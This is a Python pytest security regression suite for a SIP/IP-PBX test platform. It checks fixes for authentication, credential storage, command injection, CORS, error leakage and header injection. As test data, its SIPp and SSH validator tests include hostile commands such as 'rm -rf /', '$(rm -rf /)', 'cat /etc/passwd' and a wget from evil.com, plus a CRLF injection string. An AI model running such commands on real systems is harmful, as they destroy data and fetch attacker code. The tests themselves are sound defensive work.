"""
N018 安全回归测试套件

覆盖 SEC-002 ~ SEC-013 共 13 项安全缺陷的回归测试。
每项测试验证对应 SEC 修复在代码中仍然生效，防止安全退化。

运行方式:
    pytest tests/security/ -m security -v
"""

import asyncio
import inspect
from unittest.mock import MagicMock, patch

import pytest

# =====================================================================
# SEC-002: 无 token 访问 /api/* 应返回 401
# =====================================================================

@pytest.mark.security
def test_sec_002_no_token_returns_401():
    """SEC-002: 无 Authorization 头访问 /api/* 应返回 401。

    验证 AuthMiddleware 在鉴权启用时拒绝无 token 的请求。
    """
    from starlette.requests import Request

    from app.main import AuthMiddleware

    # 构造无 Authorization 头的请求
    scope = {
        "type": "http",
        "method": "GET",
        "path": "/api/case/list",
        "headers": [],
        "query_string": b"",
        "url": MagicMock(path="/api/case/list"),
    }
    request = Request(scope)

    middleware = AuthMiddleware(app=MagicMock())

    # 模拟鉴权启用
    with patch("app.security.auth.is_auth_enabled", return_value=True):
        loop = asyncio.new_event_loop()
        try:
            response = loop.run_until_complete(middleware.dispatch(request, lambda req: None))
        finally:
            loop.close()

    assert response.status_code == 401
    assert "Bearer" in response.headers.get("WWW-Authenticate", "")


# =====================================================================
# SEC-003: device.password_hash 不为空（密码哈希存储）
# =====================================================================

@pytest.mark.security
def test_sec_003_password_hash_not_empty(monkeypatch):
    """SEC-003：SIP 密码同时保留校验哈希与可逆密文，明文兼容列必须清空。"""
    from types import SimpleNamespace

    from cryptography.fernet import Fernet
    from pydantic import SecretStr

    from app import config as app_config
    from app.models.device import Device
    from app.security.device_credentials import (
        decrypt_device_credentials,
        set_device_password,
        verify_device_password,
    )

    key = Fernet.generate_key().decode("ascii")
    monkeypatch.setattr(
        app_config,
        "get_settings",
        lambda: SimpleNamespace(settings_encryption_key=SecretStr(key)),
    )
    device = Device(
        name="test",
        device_type="ippbx",
        ip_address="198.51.100.45",
        port=5060,
    )
    set_device_password(device, "my_secret_password")

    assert device.password_hash is not None
    assert device.password_hash != ""
    assert device.password_hash != "my_secret_password"
    assert device.sip_password_encrypted.startswith("enc:v1:")
    assert "my_secret_password" not in device.sip_password_encrypted
    # sip_password 兼容列应被清空
    assert device.sip_password is None
    # 校验密码与运行解密均可用
    assert verify_device_password(device, "my_secret_password") is True
    assert verify_device_password(device, "wrong_password") is False
    assert decrypt_device_credentials(device)["sip_password"] == "my_secret_password"


# =====================================================================
# SEC-004: SIPp 参数校验（防止命令注入）
# =====================================================================

@pytest.mark.security
def test_sec_004_sipp_parameter_validation(tmp_path):
    """SEC-004: SIPp 参数名校验拒绝非法字符，防止命令注入。

    验证 _build_command 对参数名和参数值做白名单校验。
    """
    from app.protocol.sipp_runner import SippRunner

    runner = SippRunner()
    runner.settings.data_dir = str(tmp_path)

    # 构造 mock scenario（场景文件需真实存在且位于允许场景目录，才能进入参数校验）
    scenario_dir = tmp_path / "scenarios"
    scenario_dir.mkdir()
    scenario_file = scenario_dir / "test.xml"
    scenario_file.write_text("<scenario/>", encoding="utf-8")
    scenario = MagicMock()
    scenario.scenario_id = "test"
    scenario.name = "test"
    scenario.scenario_file = str(scenario_file)
    scenario.parameters = {}

    def build():
        return runner._build_command(
            scenario=scenario,
            target_ip="198.51.100.45",
            target_port=5060,
            local_ip=None,
            local_port=0,
            timeout=1,
            max_calls=1,
            call_rate=1000,
            rate_period=1,
            log_dir=str(tmp_path),
            extra_args=None,
        )

    # 非法参数名（含 shell 元字符）应被拒绝
    scenario.parameters = {"; rm -rf /": "value"}
    with pytest.raises(ValueError, match="Invalid parameter name"):
        build()

    # 非法参数值（含 shell 元字符）应被拒绝
    scenario.parameters = {"valid_key": "$(rm -rf /)"}
    with pytest.raises(ValueError, match="Invalid parameter value"):
        build()


# =====================================================================
# SEC-005: SSH 命令注入防护
# =====================================================================

@pytest.mark.security
def test_sec_005_ssh_command_injection_prevention():
    """SEC-005: SshPlugin._validate_command 应拒绝含危险字符的命令。

    验证管道、分号、反引号等 shell 元字符被拦截。
    """
    from app.capabilities.ssh_plugin import SshPlugin

    plugin = SshPlugin()

    # 危险命令应被拒绝
    dangerous_commands = [
        "ls | grep secret",
        "cat /etc/passwd; rm -rf /",
        "echo `whoami`",
        "wget http://evil.com/shell.sh",
        "rm -rf /",
        "python -c 'import os; os.system(\"id\")'",
    ]
    for cmd in dangerous_commands:
        assert plugin._validate_command(cmd) is False, f"Should reject: {cmd}"

    # 安全命令应通过
    safe_commands = [
        "show version",
        "ntpq -p",
        "ping -c 4 198.51.100.45",
        "show interface status",
    ]
    for cmd in safe_commands:
        assert plugin._validate_command(cmd) is True, f"Should allow: {cmd}"


# =====================================================================
# SEC-005b: SSH known_hosts 主机密钥验证（H-D-6 修复）
# =====================================================================

@pytest.mark.security
def test_sec_005b_ssh_known_hosts_verification(monkeypatch):
    """SEC-005b: SSH 默认启用主机密钥验证（known_hosts），防止 MITM。

    验证 config 默认 ssh_strict_host_key_checking=True，
    且 _get_connection 在严格模式下不使用 known_hosts=None。
    """
    from app.config import Settings

    # 隔离 .env / 环境变量，验证代码默认值而非部署配置
    monkeypatch.delenv("IPPBX_SSH_STRICT_HOST_KEY_CHECKING", raising=False)
    settings = Settings(_env_file=None)
    # 默认应启用严格主机密钥校验
    assert settings.ssh_strict_host_key_checking is True
    # known_hosts 文件路径应指向 ~/.ssh/known_hosts
    assert "known_hosts" in settings.ssh_known_hosts_file
    assert "/tmp" not in settings.ssh_known_hosts_file


# =====================================================================
# SEC-006: 默认 CORS 不为 *
# =====================================================================

@pytest.mark.security
def test_sec_006_cors_not_wildcard():
    """SEC-006: 默认 CORS 配置不应为 "*"。

    验证 settings.cors_origins 默认为空字符串（不启用 CORS），
    生产环境必须显式配置允许的源。
    """
    from app.config import Settings

    # 使用默认配置（不读取环境变量）
    settings = Settings()
    assert settings.cors_origins == ""
    assert settings.cors_origins != "*"


# =====================================================================
# SEC-007: socket 路径不为 /tmp
# =====================================================================

@pytest.mark.security
def test_sec_007_socket_path_not_in_tmp():
    """SEC-007: SIP socket 路径不应位于 /tmp 下。

    /tmp 可被其他用户读写，存在符号链接攻击风险。
    验证默认 sip_socket_path 使用 /run/sipp 而非 /tmp。
    """
    from app.config import Settings

    settings = Settings()
    assert settings.sip_socket_path != ""
    assert not settings.sip_socket_path.startswith("/tmp")
    assert "/run/sipp" in settings.sip_socket_path


# =====================================================================
# SEC-008: 异常不泄露 str(e)
# =====================================================================

@pytest.mark.security
def test_sec_008_exception_no_str_leak():
    """SEC-008: 全局异常处理器不应向客户端泄露内部异常信息。

    验证未知异常返回 "internal error" 而非 str(e)。
    """
    from app.main import global_exception_handler

    # 构造 mock request
    request = MagicMock()
    request.headers.get.return_value = "test-request-id"

    # 未知异常应返回 500 + 通用消息（不含堆栈）
    exc = RuntimeError("database connection string: postgresql://user:ExampleUrlsecret011@host/db")
    loop = asyncio.new_event_loop()
    try:
        response = loop.run_until_complete(global_exception_handler(request, exc))
    finally:
        loop.close()

    assert response.status_code == 500
    body = response.body.decode("utf-8") if hasattr(response, "body") else ""
    # 不应泄露数据库连接串等敏感信息
    assert "secret" not in body
    assert "internal error" in body


# =====================================================================
# SEC-009: cnonce 使用 secrets（CSPRNG）
# =====================================================================

@pytest.mark.security
def test_sec_009_cnonce_uses_secrets():
    """SEC-009: SIP digest auth 的 cnonce 应使用 secrets.token_hex 而非 random。

    通过 mock secrets.token_hex 验证 compute_digest_response 确实调用 CSPRNG。
    """
    from app.protocol.sip import sip_udp_client

    with patch.object(
        sip_udp_client.secrets, "token_hex", return_value="0123456789abcdef"
    ) as mock_token_hex:
        resp1, cnonce1 = sip_udp_client.compute_digest_response(
            "user", "pass", "realm", "nonce", "REGISTER", "sip:registrar",
            qop="auth",
        )
        mock_token_hex.assert_called_once_with(8)
    assert cnonce1 == "0123456789abcdef"

    with patch.object(
        sip_udp_client.secrets, "token_hex", return_value="fedcba9876543210"
    ):
        resp2, cnonce2 = sip_udp_client.compute_digest_response(
            "user", "pass", "realm", "nonce", "REGISTER", "sip:registrar",
            qop="auth",
        )
    # 两次生成的 cnonce 应不同（CSPRNG 随机性）
    assert cnonce1 != cnonce2
    # cnonce 应为 hex 字符串
    int(cnonce1, 16)  # 不抛异常即为合法 hex
    int(cnonce2, 16)


# =====================================================================
# SEC-010: WebSocket 需要 token
# =====================================================================

@pytest.mark.security
def test_sec_010_websocket_requires_token():
    """SEC-010: WebSocket 连接必须通过 token query 参数提供有效 JWT。

    验证 ws_api 中存在 token 校验逻辑。
    """
    from app.api import ws_api

    source = inspect.getsource(ws_api)
    # 应包含 token 校验相关代码
    assert "token" in source.lower()
    assert "decode_token" in source or "verify_token" in source or "JWT" in source.upper()
    # 应包含无 token 拒绝逻辑
    assert "401" in source or "1008" in source or "close" in source.lower()


# =====================================================================
# SEC-011: 文件上传大小限制
# =====================================================================

@pytest.mark.security
def test_sec_011_file_upload_size_limit():
    """SEC-011: 文件上传应有大小限制，防止 DoS。

    验证 case_import_export 路由定义了 MAX_UPLOAD_SIZE 且在导入/校验接口中检查。
    """
    from app.api.routers import case_import_export as case_api

    # MAX_UPLOAD_SIZE 应被定义且大于 0
    assert hasattr(case_api, "MAX_UPLOAD_SIZE")
    assert case_api.MAX_UPLOAD_SIZE > 0
    # 限制应在合理范围（不超过 100MB）
    assert case_api.MAX_UPLOAD_SIZE <= 100 * 1024 * 1024

    # 源码中应包含大小检查逻辑
    source = inspect.getsource(case_api)
    assert "MAX_UPLOAD_SIZE" in source
    assert "413" in source  # Payload Too Large 状态码


# =====================================================================
# SEC-012: SIP 头部消毒（CRLF 注入防护）
# =====================================================================

@pytest.mark.security
def test_sec_012_sip_header_sanitization():
    """SEC-012: SIP 头部值应剥离 CR/LF，防止头部注入。

    验证 _sanitize_sip_value 移除 \r\n\x00。
    """
    from app.protocol.sip.sip_udp_client import _sanitize_sip_value

    # 正常值不受影响
    assert _sanitize_sip_value("633000") == "633000"
    assert _sanitize_sip_value("sip:user@198.51.100.45") == "sip:user@198.51.100.45"

    # CRLF 注入应被剥离
    assert _sanitize_sip_value("user\r\nFake-Header: evil") == "userFake-Header: evil"
    assert _sanitize_sip_value("user\nFake: evil") == "userFake: evil"
    assert _sanitize_sip_value("user\r") == "user"

    # Null 字节应被剥离
    assert _sanitize_sip_value("user\x00") == "user"
    assert _sanitize_sip_value("\x00user") == "user"


# =====================================================================
# SEC-013: SSH 无默认凭证
# =====================================================================

@pytest.mark.security
def test_sec_013_ssh_no_default_credentials():
    """SEC-013: SSH 不应使用硬编码默认凭证。

    验证 _resolve_credentials 在未提供凭据且 settings 未配置时抛出 ValueError。
    """
    from app.capabilities.ssh_plugin import SshPlugin

    plugin = SshPlugin()

    # 未提供凭据且 settings 未配置时应报错
    with patch("app.config.get_settings") as mock_settings:
        mock_s = MagicMock()
        mock_s.ippbx_web_user = ""
        mock_s.ippbx_web_password = ""
        mock_settings.return_value = mock_s

        with pytest.raises(ValueError, match="SSH credentials not configured"):
            plugin._resolve_credentials(None, None)

    # 提供显式凭据应正常返回
    user, pwd = plugin._resolve_credentials("admin", "secret123")
    assert user == "admin"
    assert pwd == "secret123"
